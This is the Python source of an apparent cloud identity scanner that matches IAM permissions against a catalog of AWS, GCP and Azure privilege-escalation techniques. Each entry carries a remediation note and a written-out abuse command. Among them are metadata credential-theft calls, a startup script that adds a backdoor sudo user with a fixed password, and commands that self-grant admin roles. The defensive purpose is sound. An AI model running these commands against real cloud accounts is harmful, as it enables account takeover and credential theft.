"""
NetSpecter CIEM Privilege Escalation Pathfinder Engine.
Evaluates multi-cloud IAM permissions across AWS (28+ vectors), GCP (8+ vectors),
and Azure (6+ vectors) to discover single-step and multi-hop privilege escalation paths
to administrative control.
"""

from __future__ import annotations

import logging
from collections import deque

from netspecter.cloud.cspm_models import (
    CloudAttackGraph,
    CloudGraphEdge,
    CloudGraphNode,
    CloudProvider,
    EscalationChain,
    IAMPrincipal,
    PrivilegeEscalationVector,
)
from netspecter.core.models import RiskSeverity

logger = logging.getLogger("netspecter.cloud.iam_escalation")


class AWSEscalationRule:
    """Definition for an AWS IAM privilege escalation technique."""

    def __init__(
        self,
        rule_id: str,
        title: str,
        required_permissions: list[str],
        abuse_command: str,
        severity: RiskSeverity = RiskSeverity.HIGH,
        mitre_id: str = "T1078.004",
        remediation: str = "",
    ) -> None:
        self.rule_id = rule_id
        self.title = title
        self.required_permissions = required_permissions
        self.abuse_command = abuse_command
        self.severity = severity
        self.mitre_id = mitre_id
        self.remediation = remediation


# Comprehensive catalog of 28 AWS IAM Privilege Escalation Vectors
AWS_ESCALATION_RULES: list[AWSEscalationRule] = [
    AWSEscalationRule(
        rule_id="AWS-PE-01",
        title="CreatePolicyVersion (Set Default Admin Policy)",
        required_permissions=["iam:CreatePolicyVersion"],
        abuse_command="aws iam create-policy-version --policy-arn {policy_arn} --policy-document file://admin.json --set-as-default",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Restrict iam:CreatePolicyVersion and prohibit --set-as-default on production policies.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-02",
        title="SetDefaultPolicyVersion (Switch to Inactive Admin Version)",
        required_permissions=["iam:SetDefaultPolicyVersion"],
        abuse_command="aws iam set-default-policy-version --policy-arn {policy_arn} --version-id v2",
        severity=RiskSeverity.HIGH,
        mitre_id="T1098",
        remediation="Delete historical policy versions that grant excessive privileges.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-03",
        title="CreateAccessKey (Compromise Other Admin User)",
        required_permissions=["iam:CreateAccessKey"],
        abuse_command="aws iam create-access-key --user-name {admin_user}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1078.004",
        remediation="Enforce resource constraint in IAM policy: Resource = arn:aws:iam::*:user/${aws:username}.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-04",
        title="CreateLoginProfile (Console Access Takeover)",
        required_permissions=["iam:CreateLoginProfile"],
        abuse_command="aws iam create-login-profile --user-name {target_user} --password {new_password}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1078.004",
        remediation="Prevent iam:CreateLoginProfile on users other than self.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-05",
        title="UpdateLoginProfile (Password Reset Takeover)",
        required_permissions=["iam:UpdateLoginProfile"],
        abuse_command="aws iam update-login-profile --user-name {target_user} --password {new_password}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1078.004",
        remediation="Enforce self-service password policy and restrict iam:UpdateLoginProfile to self.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-06",
        title="AttachUserPolicy (Direct Admin Policy Attachment)",
        required_permissions=["iam:AttachUserPolicy"],
        abuse_command="aws iam attach-user-policy --user-name {current_user} --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Apply permission boundaries preventing attachment of AdministratorAccess.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-07",
        title="AttachGroupPolicy (Admin Policy to Current Group)",
        required_permissions=["iam:AttachGroupPolicy"],
        abuse_command="aws iam attach-group-policy --group-name {group_name} --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Restrict iam:AttachGroupPolicy via Service Control Policy (SCP).",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-08",
        title="AttachRolePolicy (Elevate Assumable Role)",
        required_permissions=["iam:AttachRolePolicy"],
        abuse_command="aws iam attach-role-policy --role-name {target_role} --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Limit iam:AttachRolePolicy using resource ARNs and permission boundaries.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-09",
        title="PutUserPolicy (Inline Admin Policy Injection)",
        required_permissions=["iam:PutUserPolicy"],
        abuse_command="aws iam put-user-policy --user-name {current_user} --policy-name PrivEsc --policy-document file://admin.json",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Prohibit inline policy modification for non-security administrative roles.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-10",
        title="PutGroupPolicy (Inline Group Policy Injection)",
        required_permissions=["iam:PutGroupPolicy"],
        abuse_command="aws iam put-group-policy --group-name {group_name} --policy-name PrivEsc --policy-document file://admin.json",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Enforce managed policies and disallow iam:PutGroupPolicy.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-11",
        title="PutRolePolicy (Inline Role Policy Elevation)",
        required_permissions=["iam:PutRolePolicy"],
        abuse_command="aws iam put-role-policy --role-name {role_name} --policy-name PrivEsc --policy-document file://admin.json",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Restrict iam:PutRolePolicy to CI/CD infrastructure deployment roles.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-12",
        title="AddUserToGroup (Join Administrative Group)",
        required_permissions=["iam:AddUserToGroup"],
        abuse_command="aws iam add-user-to-group --user-name {current_user} --group-name Administrators",
        severity=RiskSeverity.HIGH,
        mitre_id="T1098",
        remediation="Require MFA and dual-approval workflow for group membership alterations.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-13",
        title="UpdateAssumeRolePolicy (Backdoor Role Trust Policy)",
        required_permissions=["iam:UpdateAssumeRolePolicy"],
        abuse_command="aws iam update-assume-role-policy --role-name {admin_role} --policy-document file://trust_me.json",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Guard trust policy modification with SCPs requiring PrincipalOrgID conditions.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-14",
        title="PassRole + EC2 RunInstances (Instance Profile IMDS Theft)",
        required_permissions=["iam:PassRole", "ec2:RunInstances"],
        abuse_command="aws ec2 run-instances --image-id ami-12345 --instance-type t3.micro --iam-instance-profile Name={admin_profile} --user-data file://exfil.sh",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Restrict iam:PassRole to specific instance profile ARNs and enforce IMDSv2 token hop limit 1.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-15",
        title="PassRole + Lambda Function Deployment (Serverless Execution)",
        required_permissions=["iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"],
        abuse_command="aws lambda create-function --function-name Escalate --runtime python3.11 --role {admin_role} --handler run.handler --zip-file fileb://code.zip && aws lambda invoke --function-name Escalate out.txt",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Restrict iam:PassRole with PassedToService condition for lambda.amazonaws.com.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-16",
        title="PassRole + Lambda EventSourceMapping",
        required_permissions=["iam:PassRole", "lambda:CreateEventSourceMapping"],
        abuse_command="aws lambda create-event-source-mapping --function-name {admin_function} --event-source {dynamo_arn}",
        severity=RiskSeverity.HIGH,
        mitre_id="T1548.005",
        remediation="Limit event source mapping creation to designated data pipeline principals.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-17",
        title="PassRole + Glue DevEndpoint (Interactive Root SSH)",
        required_permissions=["iam:PassRole", "glue:CreateDevEndpoint"],
        abuse_command="aws glue create-dev-endpoint --endpoint-name privesc --role-arn {admin_role} --public-key file://id_rsa.pub",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Restrict glue:CreateDevEndpoint and require VPC-only Glue endpoints.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-18",
        title="PassRole + CloudFormation CreateStack (Stack Role Execution)",
        required_permissions=["iam:PassRole", "cloudformation:CreateStack"],
        abuse_command="aws cloudformation create-stack --stack-name PrivEsc --template-body file://admin.yaml --role-arn {admin_role} --capabilities CAPABILITY_NAMED_IAM",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Lock CloudFormation deployment roles to central deployment pipelines.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-19",
        title="PassRole + DataPipeline Creation",
        required_permissions=["iam:PassRole", "datapipeline:CreatePipeline"],
        abuse_command="aws datapipeline create-pipeline --name PrivEsc --unique-id pe1",
        severity=RiskSeverity.HIGH,
        mitre_id="T1548.005",
        remediation="Limit iam:PassRole and audit AWS Data Pipeline usage.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-20",
        title="PassRole + CodeBuild Project (Build Container Execution)",
        required_permissions=["iam:PassRole", "codebuild:CreateProject", "codebuild:StartBuild"],
        abuse_command="aws codebuild create-project --name PrivEsc --service-role {admin_role} --source type=NO_SOURCE --artifacts type=NO_ARTIFACTS --environment type=LINUX_CONTAINER,image=aws/codebuild/standard:5.0,computeType=BUILD_GENERAL1_SMALL && aws codebuild start-build --project-name PrivEsc",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Ensure iam:PassRole for codebuild.amazonaws.com is scoped exclusively to build service roles.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-21",
        title="PassRole + SageMaker Notebook Creation (Jupyter Shell)",
        required_permissions=["iam:PassRole", "sagemaker:CreateNotebookInstance"],
        abuse_command="aws sagemaker create-notebook-instance --notebook-instance-name PrivEsc --instance-type ml.t3.medium --role-arn {admin_role}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Scope SageMaker role assignment with strict ABAC tags.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-22",
        title="STS AssumeRole (Cross-Role Lateral Movement)",
        required_permissions=["sts:AssumeRole"],
        abuse_command="aws sts assume-role --role-arn {target_role} --role-session-name NetSpecterEsc",
        severity=RiskSeverity.HIGH,
        mitre_id="T1078.004",
        remediation="Enforce ExternalID and aws:PrincipalArn conditions in role trust relationships.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-23",
        title="Lambda UpdateFunctionCode (Trojanize Existing Lambda)",
        required_permissions=["lambda:UpdateFunctionCode"],
        abuse_command="aws lambda update-function-code --function-name {admin_function} --zip-file fileb://backdoor.zip",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Protect production Lambda code deployment with Code Signing and CI/CD pipelines.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-24",
        title="SSM SendCommand (Root Command on EC2 with Admin Role)",
        required_permissions=["ssm:SendCommand"],
        abuse_command="aws ssm send-command --instance-ids {instance_with_admin_role} --document-name AWS-RunShellScript --parameters commands='curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/'",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1059.001",
        remediation="Restrict ssm:SendCommand to non-production instances with explicit tag conditions.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-25",
        title="SSM StartSession (Interactive Root Shell on EC2 with Role)",
        required_permissions=["ssm:StartSession"],
        abuse_command="aws ssm start-session --target {instance_with_admin_role}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1059.001",
        remediation="Enforce session logging to KMS-encrypted S3 buckets and restrict target resource ARNs.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-26",
        title="IAM CreateServiceSpecificCredential (CodeCommit Git Credential Abuse)",
        required_permissions=["iam:CreateServiceSpecificCredential"],
        abuse_command="aws iam create-service-specific-credential --user-name {admin_user} --service-name codecommit.amazonaws.com",
        severity=RiskSeverity.HIGH,
        mitre_id="T1078.004",
        remediation="Restrict iam:CreateServiceSpecificCredential to the calling user only.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-27",
        title="IAM UploadSSHPublicKey (CodeCommit / EC2 Key Injection)",
        required_permissions=["iam:UploadSSHPublicKey"],
        abuse_command="aws iam upload-ssh-public-key --user-name {target_user} --ssh-public-key-body file://id_rsa.pub",
        severity=RiskSeverity.HIGH,
        mitre_id="T1098.004",
        remediation="Restrict iam:UploadSSHPublicKey to self.",
    ),
    AWSEscalationRule(
        rule_id="AWS-PE-28",
        title="PassRole + ECS Task Execution (Privileged Container)",
        required_permissions=["iam:PassRole", "ecs:RunTask"],
        abuse_command='aws ecs run-task --cluster prod --task-definition admin-task --overrides \'{"containerOverrides": [{"name": "app", "command": ["sh", "-c", "env"]}]}\'',
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Restrict iam:PassRole on taskRoleArn and taskExecutionRoleArn.",
    ),
]


class GCPEscalationRule:
    """Definition for a Google Cloud Platform IAM privilege escalation technique."""

    def __init__(
        self,
        rule_id: str,
        title: str,
        required_permissions: list[str],
        abuse_command: str,
        severity: RiskSeverity = RiskSeverity.HIGH,
        mitre_id: str = "T1078.004",
        remediation: str = "",
    ) -> None:
        self.rule_id = rule_id
        self.title = title
        self.required_permissions = required_permissions
        self.abuse_command = abuse_command
        self.severity = severity
        self.mitre_id = mitre_id
        self.remediation = remediation


GCP_ESCALATION_RULES: list[GCPEscalationRule] = [
    GCPEscalationRule(
        rule_id="GCP-PE-01",
        title="ServiceAccount Token Minting (getAccessToken)",
        required_permissions=["iam.serviceAccounts.getAccessToken"],
        abuse_command="gcloud auth print-access-token --impersonate-service-account={target_sa}@{project}.iam.gserviceaccount.com",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1078.004",
        remediation="Remove roles/iam.serviceAccountTokenCreator from non-administrative identities.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-02",
        title="ServiceAccount Key Creation (Backdoor Persistence)",
        required_permissions=["iam.serviceAccountKeys.create"],
        abuse_command="gcloud iam service-accounts keys create sa-key.json --iam-account={target_sa}@{project}.iam.gserviceaccount.com",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Enforce GCP Organization Policy constraints/iam.disableServiceAccountKeyCreation.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-03",
        title="ServiceAccount ActAs + Compute Instance (GCE VM Escalation)",
        required_permissions=["iam.serviceAccounts.actAs", "compute.instances.create"],
        abuse_command="gcloud compute instances create pe-vm --service-account={admin_sa}@{project}.iam.gserviceaccount.com --scopes=cloud-platform --metadata=startup-script='curl -H \"Metadata-Flavor: Google\" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Restrict iam.serviceAccounts.actAs to designated service account resource names.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-04",
        title="ServiceAccount ActAs + Cloud Function Deployment",
        required_permissions=["iam.serviceAccounts.actAs", "cloudfunctions.functions.create"],
        abuse_command="gcloud functions deploy pe-fn --service-account={admin_sa}@{project}.iam.gserviceaccount.com --runtime=python310 --trigger-http --allow-unauthenticated",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Do not allow arbitrary users to assign Editor or Owner service accounts to Cloud Functions.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-05",
        title="Project IAM Policy Modification (Grant Self Owner)",
        required_permissions=["resourcemanager.projects.setIamPolicy"],
        abuse_command="gcloud projects add-iam-policy-binding {project_id} --member=user:{user_email} --role=roles/owner",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Guard project setIamPolicy with Organization Policies and privileged access management (PAM).",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-06",
        title="Compute Instance SetMetadata (GCE SSH Key Injection / Startup Script)",
        required_permissions=["compute.instances.setMetadata"],
        abuse_command="gcloud compute instances add-metadata {target_vm} --metadata=startup-script='useradd -m -s /bin/bash hacker && echo hacker:Password123! | chpasswd && usermod -aG sudo hacker'",
        severity=RiskSeverity.HIGH,
        mitre_id="T1098.004",
        remediation="Enable OS Login (enable-oslogin=TRUE) project-wide and block custom SSH key insertion.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-07",
        title="ServiceAccount ActAs + Cloud Run Service Deployment",
        required_permissions=["iam.serviceAccounts.actAs", "run.services.create"],
        abuse_command="gcloud run deploy pe-app --service-account={admin_sa}@{project}.iam.gserviceaccount.com --image=gcr.io/google-samples/hello-app:1.0",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1548.005",
        remediation="Enforce service account boundaries on Cloud Run deployments.",
    ),
    GCPEscalationRule(
        rule_id="GCP-PE-08",
        title="Implicit Delegation via ServiceAccount Token Exchange",
        required_permissions=["iam.serviceAccounts.implicitDelegation"],
        abuse_command="gcloud auth print-identity-token --audiences={target_aud} --impersonate-service-account={sa}",
        severity=RiskSeverity.HIGH,
        mitre_id="T1078.004",
        remediation="Limit service account token exchange trust domain.",
    ),
]


class AzureEscalationRule:
    """Definition for a Microsoft Azure Entra ID / RBAC privilege escalation technique."""

    def __init__(
        self,
        rule_id: str,
        title: str,
        required_permissions: list[str],
        abuse_command: str,
        severity: RiskSeverity = RiskSeverity.HIGH,
        mitre_id: str = "T1078.004",
        remediation: str = "",
    ) -> None:
        self.rule_id = rule_id
        self.title = title
        self.required_permissions = required_permissions
        self.abuse_command = abuse_command
        self.severity = severity
        self.mitre_id = mitre_id
        self.remediation = remediation


AZURE_ESCALATION_RULES: list[AzureEscalationRule] = [
    AzureEscalationRule(
        rule_id="AZURE-PE-01",
        title="RoleAssignment Write (Self-Grant Owner / Contributor)",
        required_permissions=["Microsoft.Authorization/roleAssignments/write"],
        abuse_command="az role assignment create --assignee {user_id} --role Owner --scope /subscriptions/{sub_id}",
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Disallow Microsoft.Authorization/roleAssignments/write for non-Privileged Role Administrators.",
    ),
    AzureEscalationRule(
        rule_id="AZURE-PE-02",
        title="VM RunCommand Action (Steal VM Managed Identity Token)",
        required_permissions=["Microsoft.Compute/virtualMachines/runCommand/action"],
        abuse_command='az vm run-command invoke --name {vm_name} -g {rg} --command-id RunPowerShellScript --scripts \'Invoke-RestMethod -Headers @{"Metadata"="true"} -Uri "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"\'',
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1059.001",
        remediation="Audit and restrict runCommand/action on VMs hosting high-privilege Managed Identities.",
    ),
    AzureEscalationRule(
        rule_id="AZURE-PE-03",
        title="Automation Runbook Write (Execute as Automation Account)",
        required_permissions=["Microsoft.Automation/automationAccounts/runbooks/write"],
        abuse_command="az automation runbook create -g {rg} --automation-account-name {acct} --name PeRunbook --type PowerShell",
        severity=RiskSeverity.HIGH,
        mitre_id="T1548.005",
        remediation="Retire legacy Run As accounts and restrict runbook authoring rights.",
    ),
    AzureEscalationRule(
        rule_id="AZURE-PE-04",
        title="App Service Publish Action (WebShell with Managed Identity)",
        required_permissions=["Microsoft.Web/sites/publish/action"],
        abuse_command="az webapp deploy --resource-group {rg} --name {app_name} --src-path payload.zip",
        severity=RiskSeverity.HIGH,
        mitre_id="T1548.005",
        remediation="Enforce RBAC separation between deployment credentials and production app configuration.",
    ),
    AzureEscalationRule(
        rule_id="AZURE-PE-05",
        title="Key Vault Secret Extraction (Access Administrative Credentials)",
        required_permissions=["Microsoft.KeyVault/vaults/secrets/read"],
        abuse_command="az keyvault secret show --vault-name {vault} --name AdminCredential --query value -o tsv",
        severity=RiskSeverity.HIGH,
        mitre_id="T1552.004",
        remediation="Enable Azure RBAC on Key Vaults and restrict secret read permissions using PIM.",
    ),
    AzureEscalationRule(
        rule_id="AZURE-PE-06",
        title="Entra ID Directory Role Assignment (Assign Global Admin)",
        required_permissions=["RoleManagement.ReadWrite.Directory"],
        abuse_command='az rest --method POST --uri https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments --body \'{"principalId": "{user_id}", "roleDefinitionId": "62e90394-69f5-4237-9190-012177145e10", "directoryScopeId": "/"}\'',
        severity=RiskSeverity.CRITICAL,
        mitre_id="T1098",
        remediation="Lock RoleManagement.ReadWrite.Directory to Privileged Identity Management (PIM) with approval.",
    ),
]


class IAMEscalationEngine:
    """CIEM analysis engine for privilege escalation vectors and attack graph construction."""

    def __init__(self) -> None:
        self.aws_rules = AWS_ESCALATION_RULES
        self.gcp_rules = GCP_ESCALATION_RULES
        self.azure_rules = AZURE_ESCALATION_RULES

    def evaluate_principal(
        self,
        principal: IAMPrincipal,
    ) -> list[PrivilegeEscalationVector]:
        """
        Evaluate single principal against hyperscaler privilege escalation catalogs.

        Args:
            principal: IAM entity with statements and provider info.

        Returns:
            List of confirmed privilege escalation opportunities.
        """
        findings: list[PrivilegeEscalationVector] = []

        if principal.provider == CloudProvider.AWS:
            for rule in self.aws_rules:
                if principal.has_all_permissions(rule.required_permissions):
                    findings.append(
                        PrivilegeEscalationVector(
                            id=rule.rule_id,
                            title=rule.title,
                            provider=CloudProvider.AWS,
                            source_principal=principal.name,
                            target_role_or_privilege="AdministratorAccess / Full Cloud Admin",
                            required_permissions=rule.required_permissions,
                            abuse_vector=rule.abuse_command,
                            severity=rule.severity,
                            mitre_attack_id=rule.mitre_id,
                            remediation_steps=rule.remediation,
                        )
                    )

        elif principal.provider == CloudProvider.GCP:
            for grule in self.gcp_rules:
                if principal.has_all_permissions(grule.required_permissions):
                    findings.append(
                        PrivilegeEscalationVector(
                            id=grule.rule_id,
                            title=grule.title,
                            provider=CloudProvider.GCP,
                            source_principal=principal.name,
                            target_role_or_privilege="roles/owner / Cloud Platform SuperAdmin",
                            required_permissions=grule.required_permissions,
                            abuse_vector=grule.abuse_command,
                            severity=grule.severity,
                            mitre_attack_id=grule.mitre_id,
                            remediation_steps=grule.remediation,
                        )
                    )

        elif principal.provider == CloudProvider.AZURE:
            for arule in self.azure_rules:
                if principal.has_all_permissions(arule.required_permissions):
                    findings.append(
                        PrivilegeEscalationVector(
                            id=arule.rule_id,
                            title=arule.title,
                            provider=CloudProvider.AZURE,
                            source_principal=principal.name,
                            target_role_or_privilege="Subscription Owner / Global Administrator",
                            required_permissions=arule.required_permissions,
                            abuse_vector=arule.abuse_command,
                            severity=arule.severity,
                            mitre_attack_id=arule.mitre_id,
                            remediation_steps=arule.remediation,
                        )
                    )

        return findings

    def find_multi_hop_chains(
        self,
        principals: list[IAMPrincipal],
    ) -> list[EscalationChain]:
        """
        Identify multi-step escalation chains using BFS over assumable roles and escalation vectors.

        Args:
            principals: All IAM entities in evaluated environment.

        Returns:
            List of detected multi-hop escalation paths.
        """
        principal_map: dict[str, IAMPrincipal] = {p.name: p for p in principals}
        chains: list[EscalationChain] = []

        # Find directly elevated / admin principals
        admin_principals = {p.name for p in principals if p.is_admin}

        for start_p in principals:
            if start_p.is_admin:
                continue

            # Queue: (current_principal_name, path_list)
            queue: deque[tuple[str, list[str]]] = deque([(start_p.name, [start_p.name])])
            visited: set[str] = {start_p.name}

            while queue:
                curr_name, path = queue.popleft()
                curr_p = principal_map.get(curr_name)
                if not curr_p:
                    continue

                # Check if current principal can directly escalate to admin
                direct_vectors = self.evaluate_principal(curr_p)
                if direct_vectors:
                    top_vec = direct_vectors[0]
                    full_steps = path + [f"PrivEsc:{top_vec.title}"]
                    chains.append(
                        EscalationChain(
                            source_principal=start_p.name,
                            target_destination="Full Administrator",
                            steps=full_steps,
                            vectors=direct_vectors,
                            max_severity=RiskSeverity.CRITICAL,
                            description=f"Multi-step chain: {' -> '.join(path)} then executes {top_vec.title}",
                        )
                    )
                    break

                # If reached an admin principal via role assumption
                if curr_name in admin_principals and curr_name != start_p.name:
                    chains.append(
                        EscalationChain(
                            source_principal=start_p.name,
                            target_destination=curr_name,
                            steps=path,
                            vectors=[],
                            max_severity=RiskSeverity.CRITICAL,
                            description=f"Lateral movement path: {' -> '.join(path)} gains admin rights.",
                        )
                    )
                    break

                # Explore assumable roles
                for next_role in curr_p.assumable_roles:
                    if next_role not in visited and next_role in principal_map:
                        visited.add(next_role)
                        queue.append((next_role, path + [next_role]))

        return chains

    def build_identity_attack_graph(
        self,
        principals: list[IAMPrincipal],
        escalations: list[PrivilegeEscalationVector],
    ) -> CloudAttackGraph:
        """
        Synthesize cross-cloud identity attack graph for dashboard Cytoscape visualization.
        """
        nodes: list[CloudGraphNode] = []
        edges: list[CloudGraphEdge] = []
        node_ids: set[str] = set()

        for p in principals:
            nid = f"p_{p.name}"
            node_ids.add(nid)
            risk = RiskSeverity.CRITICAL if p.is_admin else RiskSeverity.LOW
            nodes.append(
                CloudGraphNode(
                    id=nid,
                    label=p.name,
                    node_type="PRINCIPAL",
                    provider=p.provider.value,
                    risk_level=risk,
                    metadata={"principal_type": p.principal_type.value, "is_admin": p.is_admin},
                )
            )

            # Assumable role edges
            for r in p.assumable_roles:
                target_nid = f"p_{r}"
                edges.append(
                    CloudGraphEdge(
                        source=nid,
                        target=target_nid,
                        relationship="CAN_ASSUME",
                        action="sts:AssumeRole",
                        is_escalation=True,
                    )
                )

        # Add target admin sink node if escalations exist
        admin_sink_id = "sink_admin_control"
        if escalations and admin_sink_id not in node_ids:
            nodes.append(
                CloudGraphNode(
                    id=admin_sink_id,
                    label="Cloud SuperAdmin / Crown Jewels",
                    node_type="OBJECTIVE",
                    provider="Multi-Cloud",
                    risk_level=RiskSeverity.CRITICAL,
                    metadata={"objective": "Full Administrative Compromise"},
                )
            )
            node_ids.add(admin_sink_id)

        for esc in escalations:
            src_nid = f"p_{esc.source_principal}"
            edges.append(
                CloudGraphEdge(
                    source=src_nid,
                    target=admin_sink_id,
                    relationship="CAN_ESCALATE_TO",
                    action=esc.title,
                    is_escalation=True,
                )
            )

        return CloudAttackGraph(nodes=nodes, edges=edges)
